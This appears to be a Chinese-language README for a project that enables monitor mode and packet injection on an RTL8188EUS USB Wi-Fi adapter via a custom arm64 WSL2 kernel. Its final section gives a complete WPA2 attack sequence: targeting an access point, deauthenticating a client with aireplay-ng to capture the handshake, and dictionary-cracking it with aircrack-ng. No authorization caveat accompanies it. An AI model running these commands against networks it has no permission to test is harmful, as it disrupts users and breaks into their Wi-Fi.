# wsl2-r8188eu-arm64

在 **Windows 11 ARM64**（本机：Xiaomi Pad 5 / Snapdragon 860 / build 26300）上，
让 `USB\VID_0BDA&PID_8179`（Realtek **RTL8188EUS**，设备管理器里显示 `802.11n NIC`）
拿到 **真正的 monitor 模式 + 帧注入** 能力。

## 为什么不是"Windows 驱动"

Windows 的 NDIS 无线栈**不实现** RF monitor/Packet Injection：
没有任何 NDIS 6.x Wi-Fi miniport 能给出 radiotap 帧或发送裸 802.11 帧
（唯一的例外是专用硬件 AirPcap，自带私有驱动）。
所以就算把 8188EUS 的 Windows 驱动编译成 ARM64 装上去，也只能当普通 STA 上网，
`aireplay-ng` / `aircrack-ng` 的注入链路一行都跑不了。

再加上：Realtek 的 `rtwlanu` 只有 amd64/x86 二进制，ARM64 版从未发布；
微软 Update Catalog 里 `RTL8188EUS` 零条目、`RTL8188EU` 的 144 条全是 x86/x64 包。

因此本仓库交付的是**唯一能落地的 ARM64 方案**：
GitHub Actions 云编译一套 **arm64 WSL2 内核 + aircrack-ng rtl8188eus 驱动模块**，
用 usbipd-win（官方有 `arm64.msi`）把这颗 USB 网卡直通进 WSL2，
由 Linux 侧完成抓包/注入/破解 —— 这正是 `WifiIn` 要的东西。

## 产物

`dist/` 目录：

| 文件 | 用途 |
|---|---|
| `Image` | WSL2 自定义内核（arm64，含 usbip + cfg80211 + mac80211） |
| `vmlinux` | 备用内核镜像（`Image` 启动失败时换它） |
| `modules.tar.gz` | 内核模块树，解到 `/lib/modules/` |
| `8188eu.ko` | **rtl8188eus 驱动（monitor + injection）** |
| `rtl8188eufw.bin` | 芯片固件 |

## 部署

```powershell
# Windows 侧（管理员）
.\windows\deploy.ps1 -KernelImage C:\Users\ubs\wsl-kernel\Image
```

```bash
# WSL 侧
sudo apt install -y aircrack-ng iw wireless-tools
bash wsl/install.sh /mnt/c/Users/ubs/Downloads/wsl2-arm64-r8188eu
```

## 注入验证

```bash
sudo airmon-ng check kill
sudo ip link set wlan0 down
sudo iw dev wlan0 set type monitor
sudo ip link set wlan0 up
sudo airodump-ng wlan0                  # 能看到周边 AP 信标 = 抓包 OK
sudo aireplay-ng --test wlan0           # Injection is working! = 注入 OK
```

## 抓包 + 破解（WPA2 握手）

```bash
# 1) 锁定目标
sudo airodump-ng -c <CH> --bssid <AP_MAC> -w cap wlan0
# 2) 踢一个客户端触发 4-way handshake
sudo aireplay-ng -0 5 -a <AP_MAC> -c <STA_MAC> wlan0
# 3) 抓到 EAPOL 后离线跑字典
aircrack-ng -w /usr/share/wordlists/rockyou.txt cap-01.cap
```

## 已知限制

- WSL2 内核必须通过 `.wslconfig` 指定；每次 `wsl --shutdown` 后 usbip 需重新 `attach`。
- 8188EUS 是 2.4GHz 单频 802.11n，只覆盖 1–13 信道，无 5GHz。
- `CONFIG_MODULE_SIG` 在本内核关闭，模块为未签名加载，仅用于自用环境。

